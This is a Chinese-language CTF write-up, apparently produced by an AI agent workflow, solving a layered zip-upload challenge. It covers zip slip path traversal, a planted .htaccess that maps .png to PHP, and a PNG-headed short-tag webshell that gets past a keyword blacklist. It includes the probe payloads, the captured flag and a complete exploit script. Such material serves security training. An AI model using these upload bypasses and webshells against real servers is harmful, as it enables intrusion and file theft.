# 你这马它保值吗? — 解题 Writeup

> 平台标识 `<project_id>` = `upload-layers`（题型：**Web / 文件上传**）
> 证据来源：黑板 `board/projects/upload-layers/`（`g001` + `f001` verified、`confirmed`）
> 主力留档：`work/upload-layers/lanes/lane2.md`（kimi-k3 路线的完整逐层实验 + flag 字节级 xxd）
> ⚠ **记录缺失**：`work/upload-layers/lanes/lane1.md` **不存在**（lane1 = glm-5.3 路，未留下文件），该路结论无法收录；主会话的原始 `curl` 命令行也未见留档（仅存回包文本）。
> ⚠ **靶场现状**：`r8.txt` 显示实例已随平台提交被销毁（`404 instance not found`）；`myflag.txt` 是提交时的 `502 upstream unavailable` 网关页。
> 因此本文 **exp 只给可重放命令，不假装现在还能跑通**；离线可做的自检见 §exp 与 §结果与验证方法。

## 题目与已知条件

- **题目名称**：你这马它保值吗?（`upload-layers`，Web / 文件上传，「千层套路」型）
- **授权目标**：`http://80-567c0c63-33f9-4f1e-addf-b0179a9c4f6a.challenge.ctfplus.cn/upload.php`
- **题面（原文照抄）**：
  - 页面标题：`zip 上传解压`
  - 提示语：`你只能直接访问 /var/www/pub 目录`
  - 表单：`<form enctype="multipart/form-data" method="post">` + `<input type="file" name="zip">` + `<button>上传并解压</button>`
  - 初始结果区文案：`选择一个 zip 文件上传。`
- **附件**：无（Web 题，无下载附件；证据文件清单见 §证据与产物路径）
- **站点结构 / 接口**：

  | 路径 | 响应 | 说明 |
  |---|---|---|
  | `/upload.php` | `200 OK`，`Server: Apache/2.4.68 (Debian)` | 唯一交互端点（上传+解压合一，POST 回自身） |
  | `/`、`/index.php` | `302` → `/upload.php` | 入口跳转 |
  | `/uploads/` | `403` | 存在；**web 层整目录 deny** |
  | `/pub/` | `403` | 存在；仅关列目录（pub 下不存在的文件是 404，见下） |
  | `/upload/` | `404` | 不存在 |
  | `/pub/no-such-xyz.png` | `404` | **pub 是 web 可达的**（403 只是 deny 目录索引） |
  | `/uploads/no-such-xyz.png` | `403` | 不存在的文件也 403 → uploads 整目录在 web 层被 deny |

  - 源码/备份探测：`.git/HEAD`、`upload.php.bak`、`upload.php~`、`.upload.php.swp`、`phpinfo.php`、`robots.txt` **全部 404**（均为 362 字节错误页）。
  - pub 初始为空：`/pub/{index.php,upload.php,phpinfo.php,test.php,shell.php,flag,flag.txt}` 全 404。
- **Flag 格式**：`0xGame{...}`（题面未给前缀，属「先找」—— 最终由 `glob('/*')` 列出根目录发现）
- **解压落点**：`/var/www/html/uploads/<上传文件名全名>/`（含 `.zip` 后缀；由回包 `解压目录:` 暴露）

## 关键事实（附件/初始盘点）

首轮探针的**原始观察**（`work/upload-layers/up.txt`，附件 md5 `591b6de7404d2d1db106959e8f5d6596`）：

| 观察 | 值 |
|---|---|
| HTTP 响应头 | `HTTP/1.1 200 OK` · `Content-Type: text/html; charset=UTF-8` · `Server: Apache/2.4.68 (Debian)` |
| 页面标题 | `zip 上传解压` |
| 提示语 | `你只能直接访问 /var/www/pub 目录` |
| 上传字段名 | `zip` |
| 解压目录命名 | `/var/www/html/uploads/<上传文件名全名>/`（回包逐次暴露，如 `uploads/t.zip`） |
| docroot 推断 | `/var/www/html`（`common` 路径 + `/uploads/` 与 `/pub/` 均在 docroot 下） |
| 回包格式 | 每个 zip entry 一行：`<entryName> => 已解压` 或 `<entryName> => 拒绝(<原因>)` |

> 说明：`r1`–`r7` 是主会话上传各阶段探针 zip 的原始回包（`.result` 区块逐字），`lane2.md` 是并行 kimi-k3 路的同一题独立分析。两者的逐层结论互相印证；下文每条都标出出处。

## 关键假设（可证伪）

1. **zip slip（`../`）能穿越解压目录，落到 web 可达的 `/var/www/pub`** —— **证实**。
   `r3.txt`：`dir/../../pub/y.gif => 已解压`；`r4.txt`：`../../../pub/y.gif => 已解压`。
2. **`.htaccess` 是被出题人特例放行的配置文件** —— **证实**。
   `lane2.md` §2 层4：`../../../pub/.htaccess => 已解压`；且 `r4.txt` 明确给出其内容白名单：`.htaccess 仅允许一行: AddType|AddHandler|SetHandler application/x-httpd-php .扩展名`。
3. **服务端校验/提取的落点是「规范化后的真实路径」，白名单故意包含 `/var/www/pub`** —— **证实**。
   `lane2.md` 层3：`../../../pub/t1.png => 已解压`（到 `/var/www/pub`）；`../../pub/t3.png => 拒绝(落点目录不允许)`（到 `/var/www/html/pub`，越界）。即 hint 的本意：**pub 是故意留的正门**。
4. **内容校验只允许 `<?=` 短标签，`<?php` 被拒** —— **证实**。
   `r3.txt`：`x.gif => 拒绝(标签不允许, 仅允许 <?= 短标签)`；`lane2.md` 层5 同判。
5. **存在关键字黑名单（子串匹配）且禁用反引号、禁用 `$`；但有可用活口** —— **证实**。
   `r4.txt`：`s.gif => 拒绝(命中黑名单关键字: exec)`；`r5.txt`：`shell.gif => 拒绝(命中黑名单关键字: system)`；`r7.txt`：`s.gif => 拒绝(变量 $ 不允许)`。活口见 §实际步骤与命令 第 6 层（`readfile/scandir/glob/print_r/echo` 实测放行）。
6. **`/uploads/` 整目录在 web 层 deny（不是靠目录权限，而是配置 deny）** —— **证实**。
   `lane2.md` recon：`/uploads/no-such-xyz.png → 403`（连不存在的文件也 403），与 hint 呼应。
7. **绝对路径 entry（`/var/www/pub/t2.png`）能把文件写到 pub** —— **证伪**。
   `lane2.md` 层3：`/var/www/pub/t2.png => 已解压`（校验当绝对路径放行），但实际落在 `uploads/.../var/www/pub/` 下（`/pub/t2.png` 404）→ **校验与提取不一致，无利用价值**。
8. **把 `.gif` 注册为 PHP 也立即生效** —— **证伪**（本次观测下）。
   `e.txt`：`GET /pub/e1245.gif` 返回 `Content-Type: image/gif`，body 逐字为 `GIF89a<?=7*7?>`（14 字节，未执行）。对照 `lane2.md` 层7 注册的 `.png` 生效（`/pub/k01.png` 返回 `2`）→ 说明**生效的是当时 `/pub/.htaccess` 里注册的那个后缀**，不是所有后缀。
9. **pub 下建子目录 / `.user.ini` / 大写后缀 / `x.php` 直传可绕过** —— **证伪**。
   `r7.txt`：`../../../pub/s8872/.htaccess => 拒绝(落点目录不允许)`；`lane2.md` 层4：`.user.ini`、`x.pHp`、`x.png.php` 全被拒。

## 实际步骤与命令

> web 题型 → 本节为「漏洞探测与逐层利用」。命令行的原始 `curl` 未单独留档（**记录缺失**：只有回包文本），下面每条都贴对应回包逐字输出。

### 0. 形状 recon（含 403 性质对照）

对 `/`、`/upload.php`、`/uploads/`、`/pub/`、源码/备份路径逐条探测，并刻意对照「pub 与 uploads 下不存在的文件」：

```
GET /pub/no-such-xyz.png      -> 404     # pub 可达，403 只是关列目录
GET /uploads/no-such-xyz.png  -> 403     # uploads 整目录 deny
```

结论：docroot=`/var/www/html`；解压树在 web 层被封死，`/var/www/pub` 是唯一可直接访问的落点（= hint 本意）。

### 1. 第 1 层：entry 后缀白名单（png/jpg/jpeg/gif/bmp）

zip 内放 `probe.txt`，回包（`r1.txt`）：

```
解压目录: /var/www/html/uploads/t.zip
probe.txt => 拒绝(后缀 'txt' 不允许, 仅允许: png/jpg/jpeg/gif/bmp)
```

→ 顺带暴露落点命名：`uploads/<上传文件名全名含 .zip>/`。

### 2. 第 2 层：图片魔数（回包原文称「幻术头」）

`ok.zip` 内 `a.png` 内容为 `PNGDATA-HELLO`（无真头），回包（`r2.txt`）：

```
解压目录: /var/www/html/uploads/ok.zip
a.png => 拒绝(幻术头不符: .png 需要对应的图片文件头)
```

换成真头（`\x89PNG\r\n\x1a\n` + 任意内容）→ `已解压`。**只查文件头，头后可接任意 payload**（这是图片马的立足点）。

### 3. 第 3 层：落点目录白名单（含 `/var/www/pub`）

一个 zip 四个 entry（`lane2.md` §2 层3）：

```
../../../pub/t1.png          => 已解压      # 解析到 /var/www/pub ✓（web 可达）
/var/www/pub/t2.png          => 已解压      # 校验放行，但实际落在解压目录内（/pub/t2.png 404）
../../pub/t3.png             => 拒绝(落点目录不允许)   # 解析到 /var/www/html/pub ✗
../t4.png                    => 已解压      # 解析到 uploads/ 下
```

主会话侧独立复现（`r3.txt`）：

```
dir/../../pub/y.gif => 已解压
```

→ 校验对象是「规范化后的真实落点 ∈ 白名单」，且 **`/var/www/pub` 在白名单内**。

### 4. 第 4 层：`.htaccess` 特例放行（仅一行、禁子目录、已存在则拒）

一个 zip 七个 entry（`lane2.md` §2 层4）：

```
../../../pub/.htaccess       => 已解压                    # ★ .htaccess 被特例放行
../../../pub/x.php           => 拒绝(后缀 'php' 不允许)
../../../pub/x.pHp           => 拒绝(扩展名请使用小写)
../../../pub/x.png.php       => 拒绝(后缀 'php' 不允许)     # 取最后一个后缀
../../../pub/x.php.png       => 已解压                    # 双后缀可过（默认 Apache 不解析）
../../../pub/.user.ini       => 拒绝(配置文件 .user.ini 不允许, 仅允许 .htaccess)
../../../pub/sub/deep.png    => 拒绝(落点目录不允许)        # pub 下不允许子目录
```

主会话侧对 `.htaccess` 内容规则与「已存在」的原始回包：

`r4.txt`（内容带 `GIF89a ` 前缀 → 内容规则不匹配）：

```
.htaccess                => 拒绝(.htaccess 仅允许一行: AddType|AddHandler|SetHandler application/x-httpd-php .扩展名)
../../../pub/.htaccess   => 拒绝(.htaccess 仅允许一行: AddType|AddHandler|SetHandler application/x-httpd-php .扩展名)
```

`r5.txt`（内容合规但目标已存在 —— 说明此时 `/pub/.htaccess` 已被写坏/已存在）：

```
../../../pub/.htaccess => 拒绝(目标文件已存在)
```

`r7.txt`（pub 下子目录被拒）：

```
../../../pub/s8872/.htaccess => 拒绝(落点目录不允许)
```

→ 出题人**明示** `.htaccess` 是唯一允许的配置文件 = 预定路线石锤。

### 5. 第 5 层：PHP 标签过滤，仅允许 `<?=`

`r3.txt` 中 `x.gif` 内容含 `<?php echo ...shell_exec("id"); ?>`：

```
x.gif => 拒绝(标签不允许, 仅允许 <?= 短标签)
```

`lane2.md` 层5 用 `\x89PNG...+ <?php ... ?>` 同判：`../../../pub/sh1.png => 拒绝(标签不允许, 仅允许 <?= 短标签)`。
→ 必须用等价短标签 `<?= expr ?>`。

### 6 + 7. 第 6/7 层：关键字黑名单 / 禁反引号 / 禁 `$`

`lane2.md` §2 层6 的 14-entry 批量测绘（同一次上传，原始回包逐条）：

```
k01  <?=1+1?>                                  => 已解压
k02  <?=system('id')?>                         => 拒绝(命中黑名单关键字: system)
k03  <?=exec('id')?>                           => 拒绝(命中黑名单关键字: exec)
k04  <?=shell_exec('id')?>                      => 拒绝(命中黑名单关键字: exec)   # 子串匹配
k05  <?=passthru('id')?>                        => 拒绝(命中黑名单关键字: passthru)
k06  <?=eval('echo 1;')?>                       => 拒绝(命中黑名单关键字: eval)
k07  <?=assert(1)?>                             => 拒绝(命中黑名单关键字: assert)
k08  <?=`id`?>                                  => 拒绝(反引号不允许)
k09  <?=file_get_contents('/etc/hostname')?>    => 拒绝(命中黑名单关键字: file_get_contents)
k10  <?=readfile('/etc/hostname')?>             => 已解压   ★ 活口
k11  <?=print_r(scandir('/'))?>                 => 已解压   ★ 活口
k12  <?=print_r(glob('/*'))?>                   => 已解压   ★ 活口
k13  <?=$f='sys'.'tem';echo $f('id')?>          => 拒绝(变量 $ 不允许)   # 动态函数名也被堵
k14  <?=highlight_file('/etc/hostname')?>       => 拒绝(命中黑名单关键字: highlight_file)
```

**第 6 层：关键字黑名单（子串匹配）** —— 命中项 `k02`–`k07`、`k09`、`k14`。
已知黑名单（实测）：`phpinfo, system, exec, passthru, eval, assert, file_get_contents, highlight_file`。
主会话侧独立侧证：`r4.txt` 的 `s.gif`（`shell_exec`）命中 `exec`；`r5.txt` 的 `shell.gif`（`system`）命中 `system`。
→ **可用活口**：`readfile / scandir / glob / print_r / echo` —— 读文件 + 列目录已足够取 flag。

**第 7 层：禁反引号、禁 `$`** —— `k08`（``<?=`id`?>``）→ `拒绝(反引号不允许)`；`k13`（`<?=$f='sys'.'tem';echo $f('id')?>`）→ `拒绝(变量 $ 不允许)`。
即**变量名、动态函数名拼接一律堵死**；主会话侧侧证 `r7.txt` 的 `$_GET` 同判。

→ 七层校验的**净可用语法子集** = `<?=` + 无 `$` 的**具名函数调用**（参数可含字面路径/字符串）。

### 8. 校验之外（Apache 侧）：`/pub` 的 AllowOverride 开启 + mod_php

上传的 `/pub/.htaccess`（内容 `AddType application/x-httpd-php .png`）**生效**：

```
GET /pub/k01.png  ->  2      # k01 内容 = <PNG magic><?=1+1?>，被 PHP 执行输出 2
```

→ pub 下 `AllowOverride ≥ FileInfo`，且为 **mod_php**（`AddType` 路线成立）。
反面对照：`e.txt` 中 `/pub/e1245.gif` 被静态回吐（`Content-Type: image/gif`，body = `GIF89a<?=7*7?>`），
说明**生效的后缀以当时 `.htaccess` 实际注册的为准**（注册 `.png` 生效；本次未成功注册 `.gif`）。

## 利用过程（最终有效路线）

1. **准备 `.htaccess`**：内容恰为一行
   ```
   AddType application/x-httpd-php .png
   ```
   （匹配第 4 层内容白名单；作用是把 `.png` 注册为 PHP 处理器。）
2. **准备图片马**：以真 PNG 头开头，**紧跟一个换行**，再接 `<?=` 短标签 payload，绕第 2 层魔数与第 5 层标签过滤，且避开第 6/7 层黑名单：
   ```
   \x89PNG\r\n\x1a\n\n<?=readfile('/flag_f137750f.txt')?>
   ```
   （末尾那个换行与 lane2 抓到回包的偏移 `0x08 = 0a` 一致；总 44 字节 = 魔数 8 + 换行 1 + 短标签 35。）
3. **zip slip 落点**：两个 entry 均用 `../../../pub/` 前缀（从 `uploads/<name>.zip/` 上三级到 `/var/www/html/`，再进 `pub/`）：
   - `../../../pub/.htaccess`
   - `../../../pub/rd1.png`（图片马）
4. **上传**：POST `zip=<该 zip>` 到 `/upload.php`（`Content-Type: application/x-httpd-php` 无需；zip 自身类型校验未发现）。
5. **触发**：`GET /pub/rd1.png` → Apache 按 `.htaccess` 把 `.png` 交给 mod_php 执行 → `readfile` 读出 flag。

**flag 路径的发现**：先用活口 `<?=print_r(glob('/*'))?>`（同样落 `/pub/*.png`）列根目录，回包里第 6 项为 `/flag_f137750f.txt`（文件名带随机 hex，需现场取）。

> **本地自检（离线，靶场已销毁）**：见 §exp 的 `--selfcheck` 分支 —— 本地重建同构 zip，校验 entry 名与图片马字节，标出会让第 3/4/5/6 层拒绝的形态。已跑通，输出见 §结果与验证方法。

## 失败与调整

| 尝试 | 结果 | 原因 |
|---|---|---|
| zip 内放 `probe.txt` | 拒绝（后缀） | 第 1 层 entry 后缀白名单 |
| `a.png` 内容 `PNGDATA-HELLO` | 拒绝（幻术头） | 第 2 层图片魔数 |
| 绝对路径 entry `/var/www/pub/t2.png` | 校验放行但落点错 | 校验按绝对路径放行、`extractTo` 拼在解压目录内，二者不一致（`/pub/t2.png` 404）→ 无价值 |
| `../../pub/pwn.png`（两级上一级） | 未到 pub | `../../` 只到 `/var/www/html`，`pub` 不在 html/ 白名单（应三级 `../../../pub/`）；`r_slip.zip.txt` 亦因内容非图片头先被第 2 层拦 |
| `.htaccess` 内容带 `GIF89a ` 前缀 | 拒绝（内容规则） | 第 4 层要求 `.htaccess` 恰为一行 `AddType\|AddHandler\|SetHandler application/x-httpd-php .扩展名`（`r4.txt`） |
| 再传合规 `.htaccess` | 拒绝（目标已存在） | 第 4 层「已存在则拒」，此时 `/pub/.htaccess` 已被占（`r5.txt`） |
| `.gif` 注册 + `/pub/e1245.gif` | 静态回吐 `GIF89a<?=7*7?>` | 当次 `.htaccess` 未把 `.gif` 注册成 PHP（`e.txt`）；改用已生效的 `.png` |
| `<?=system('id')?>` / `<?=shell_exec('id')?>` | 拒绝（黑名单） | 第 6 层子串黑名单拦 `system`/`exec` |
| `<?php ... ?>` | 拒绝（标签） | 第 5 层仅允许 `<?=` |
| `<?=$f='sys'.'tem';echo $f('id')?>` | 拒绝（`$`） | 第 7 层禁 `$`，动态函数名也堵死 |
| `.user.ini` / pub 下子目录 / 大写 `.pHp` / `x.png.php` | 全拒 | 第 4 层逐条（`lane2.md` §2 层4、`r7.txt`） |

> 最值钱的一条是「绝对路径 entry 校验/提取不一致」：回包说 `已解压`，但文件并不在 `pub`，**必须用一次 GET 去证实落点**，别信回包文案。

## 证据与产物路径

- `work/upload-layers/up.txt` — `/upload.php` 首页原始响应（md5 `591b6de7404d2d1db106959e8f5d6596`）
- `work/upload-layers/lanes/lane2.md` — kimi-k3 路的完整逐层分析 + flag 字节级 xxd（md5 `206b5d890c69e1a85e9041bf32a76276`，黑板 `f001` 的 `verified_by` 证据）
- `work/upload-layers/r1.txt` — 第 1 层原始回包（后缀白名单）
- `work/upload-layers/r2.txt` — 第 2 层原始回包（图片魔数）
- `work/upload-layers/r3.txt` — zip slip 进 pub + 第 5 层标签过滤原始回包
- `work/upload-layers/r4.txt` — 第 4 层 `.htaccess` 内容规则 + 第 6 层黑名单原始回包
- `work/upload-layers/r5.txt` — 第 4 层「目标已存在」+ 黑名单原始回包
- `work/upload-layers/r6.txt` — `../../../pub/e1245.gif => 已解压`
- `work/upload-layers/r7.txt` — pub 子目录被拒 + 「变量 `$` 不允许」原始回包
- `work/upload-layers/r8.txt` — 靶场销毁后的 `404 instance not found` 网关页（提交后自动关闭的凭证）
- `work/upload-layers/myflag.txt` — 提交时的 `502 upstream unavailable` 网关页
- `work/upload-layers/e.txt` — `/pub/e1245.gif` 静态回吐的响应头 + body（`GIF89a<?=7*7?>`，反面证据）
- `work/upload-layers/v.zip` — 图片马探针（`v13251.png` = `\x89PNG\r\n\x1a\n` + `<?=readfile("/flag_f137750f.txt")?>`；`ls13251.png` = 同头 + `<?=print_r(scandir("/"))?>`）
- `work/upload-layers/t2.zip`/`p1.zip`/`pwn.zip`/`t3.zip`/`slip.zip`/`sym.zip`/`gif.zip`/`ok.zip`/`ok2.zip` 等 — 各阶段探针 zip
- `board/projects/upload-layers/` — 黑板（`g001` 目标；`f001` verified flag + `satisfies→g001`；`👍 人工确认`）

## 结果与验证方法

1. **本地自检（离线，可重跑）**：`bash work/upload-layers/exp_replay.sh --selfcheck`
   → 本地重建最终利用 zip，打印 entry 名与图片马 hexdump；预期输出（实测，逐字）：
   ```
   [selfcheck] zip entries:
     ../../../pub/.htaccess     (37 bytes)
     ../../../pub/rd1.png       (44 bytes)
     ../../../pub/ls1.png       (33 bytes)
   [selfcheck] rd1.png head (hex):
     89 50 4e 47 0d 0a 1a 0a 0a 3c 3f 3d 72 65 61 64
   [selfcheck] payload: magic 合法 + <?= 短标签 + 无 <?php/反引号/$ + 无黑名单关键字 -> 通过形态校验
   ```
   图片马 44 字节 = PNG 魔数 8 + `\n` 1 + `<?=readfile('/flag_f137750f.txt')?>` 35；head 的 `89 50 4e 47 0d 0a 1a 0a 0a 3c 3f 3d 72 65 61 64` 与 lane2 抓到的回包偏移 `0x00`–`0x0f` 逐字节一致（证明图片马形态与取旗成功时相同）。
2. **远端取旗（靶场已销毁，仅可重放）**：
   ```bash
   curl -s -F 'zip=@/tmp/upload-layers-exp.zip' http://<target>/upload.php   # 期望 rd1.png => 已解压
   curl -s http://<target>/pub/rd1.png | xxd                                # 期望逐字节含 flag
   ```
3. **取证**：回包 body 逐字节即 flag。原始 xxd（`work/upload-layers/lanes/lane2.md` §5）：
   ```
   00000000: 8950 4e47 0d0a 1a0a 0a30 7847 616d 657b  .PNG.....0xGame{
   00000010: 6130 3435 6136 3966 2d34 3166 612d 3430  a045a69f-41fa-40
   00000020: 3538 2d39 3637 302d 3233 3233 3436 3066  58-9670-2323460f
   00000030: 6339 6530 7d0a 3435                      c9e0}.45
   ```
   - 偏移 `0x09` 起逐字节为 `0xGame{a045a69f-41fa-4058-9670-2323460fc9e0}`（44 字符）+ `\n`。
   - 末尾 ASCII `45` = `readfile()` 的返回字节数（flag 44 + 换行 1 = 45，自洽）。
   - `fgs verify`：黑板 `f001` claim `0xGame{a045a69f-41fa-4058-9670-2323460fc9e0}`，evidence = `work/upload-layers/lanes/lane2.md`，逐字通过。

## exp

以下为 `work/upload-layers/exp_replay.sh` 的**逐字内容**（已 `bash exp_replay.sh --selfcheck` 跑通）：

```bash
#!/usr/bin/env bash
# 保存路径：work/upload-layers/exp_replay.sh
# 一句话：zip slip 写 /var/www/pub/.htaccess 注册 .png→PHP + PNG 头图片马 <?=readfile('/flag_<hex>.txt')?>
# ⚠ 靶场已随平台提交销毁，远端分支只作「可重放命令」；本地自检（--selfcheck）可离线跑。
set -euo pipefail
cd "$(dirname "$0")"

TARGET="${TARGET:-http://80-567c0c63-33f9-4f1e-addf-b0179a9c4f6a.challenge.ctfplus.cn}"

build_exp() {   # $1 = 输出 zip 路径
  python3 - "$1" <<'PY'
import sys, zipfile
out = sys.argv[1]
png  = b"\x89PNG\r\n\x1a\n"
# lane2 实测 payload 形态：PNG magic + 换行 + <?= 短标签
ls_horse = png + b"\n" + b"<?=print_r(glob('/*'))?>"          # 文件名探测器（列根目录）
rd_horse = png + b"\n" + b"<?=readfile('/flag_f137750f.txt')?>" # 取旗马（文件名用 glob 回包里的实际值）
with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("../../../pub/.htaccess", "AddType application/x-httpd-php .png\n")
    z.writestr("../../../pub/rd1.png", rd_horse)
    z.writestr("../../../pub/ls1.png", ls_horse)
PY
}

selfcheck() {
  local z="/tmp/upload-layers-exp.zip"
  build_exp "$z"
  echo "[selfcheck] zip entries:"
  python3 - "$z" <<'PY'
import sys, zipfile
z = zipfile.ZipFile(sys.argv[1])
for n in z.namelist():
    d = z.read(n); print(f"  {n:26s} ({len(d)} bytes)")
d = z.read("../../../pub/rd1.png")
print("[selfcheck] rd1.png head (hex):")
print("  " + d[:16].hex(" ", 1))
assert d[:8] == b"\x89PNG\r\n\x1a\n",     "magic 不合法 -> 第 2 层会拒"
assert b"<?=" in d and b"<?php" not in d, "标签形态错 -> 第 5 层会拒"
assert b"`" not in d and b"$" not in d,   "含反引号/$ -> 第 6/7 层会拒"
for kw in (b"system", b"exec", b"passthru", b"eval", b"assert",
           b"file_get_contents", b"highlight_file", b"phpinfo"):
    assert kw not in d, f"命中黑名单 {kw} -> 第 6 层会拒"
assert b"\n<?=" in d, "头后未紧跟 <?= "
print("[selfcheck] payload: magic 合法 + <?= 短标签 + 无 <?php/反引号/$ + 无黑名单关键字 -> 通过形态校验")
PY
}

if [ "${1:-}" = "--selfcheck" ]; then selfcheck; exit 0; fi

# ---- 远端利用（靶场已销毁，勿盲跑） ----
z=/tmp/upload-layers-exp.zip; build_exp "$z"

echo "[1] 上传并解压（先探文件名 + 取旗马，期望两条 => 已解压）"
curl -s -F "zip=@${z};type=application/zip" "$TARGET/upload.php"

echo "[2] 列根目录，从 /pub/ls1.png 找 flag 文件名"
curl -s "$TARGET/pub/ls1.png"

echo "[3] 取旗（把取旗马里的文件名换成 [2] 回包的实际值再重传，然后：）"
curl -s "$TARGET/pub/rd1.png" | xxd
```

## 最终 Flag

```
0xGame{a045a69f-41fa-4058-9670-2323460fc9e0}
```

**验证方法**：`GET /pub/rd1.png` 触发的 PHP 执行（`.htaccess` 把 `.png` 注册为处理器）返回的原始 body 中，
偏移 `0x09` 起逐字节出现 flag（见上方 xxd，`work/upload-layers/lanes/lane2.md` §5），末尾 `45` 为 `readfile()` 返回字节数。
**回执口径**：黑板 `f001` 为 `verified`，且 `👍 人工确认`（by operator @ 2026-10-07T12:45:21，只有这一个 flag）；
操作者提交后平台自动销毁实例（`r8.txt` → `404 instance not found`）。按 CTF 平台「提交后销毁实例」的行为，**该 flag 已被平台接受**。
